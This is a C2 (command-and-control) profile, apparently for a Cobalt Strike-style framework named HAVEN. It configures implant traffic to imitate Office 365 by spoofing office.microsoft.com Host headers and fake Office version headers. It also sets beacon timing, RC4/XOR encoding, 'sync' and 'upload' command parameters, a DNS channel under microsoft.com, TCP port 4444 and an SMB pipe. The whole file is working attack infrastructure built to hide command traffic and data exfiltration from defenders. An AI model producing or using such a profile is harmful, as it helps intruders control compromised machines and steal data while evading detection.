# HAVEN C2 — Microsoft Profile
# Mimics Office 365 traffic for stealth

set user_agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0 Safari/537.36";
set sleep 180;
set jitter 25;
set encryption "rc4";
set xor_key 0xDD;
set base64_url_safe false;
set http_get_uri "/office/";
set http_post_uri "/sync/";
set metadata_prepend "M";
set metadata_append "S";

http-get {
    header "Host" "office.microsoft.com";
    header "Accept" "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
    header "Accept-Language" "en-US,en;q=0.9";
    header "Accept-Encoding" "gzip, deflate, br";
    header "Connection" "keep-alive";
    header "X-Office-Version" "16.0.12000.20000";
    parameter "corr" "XXXXXXXXXXXXXXXX";
    parameter "session" "XXXXXXXXXXXXXXXX";
    parameter "cmd" "sync";
}

http-post {
    header "Host" "office.microsoft.com";
    header "Content-Type" "application/json";
    header "Accept" "application/json";
    header "Accept-Encoding" "gzip, deflate, br";
    header "Connection" "keep-alive";
    header "X-Office-Version" "16.0.12000.20000";
    parameter "corr" "XXXXXXXXXXXXXXXX";
    parameter "session" "XXXXXXXXXXXXXXXX";
    parameter "cmd" "upload";
}

metadata {
    prepend "M";
    append "S";
    xor 0xDD;
    base64 false;
    mask 0;
}

dns {
    domain "microsoft.com";
    subdomain "office";
    record_types ["TXT", "A"];
}

tcp {
    port 4444;
}

smb {
    pipe "microsoft";
}
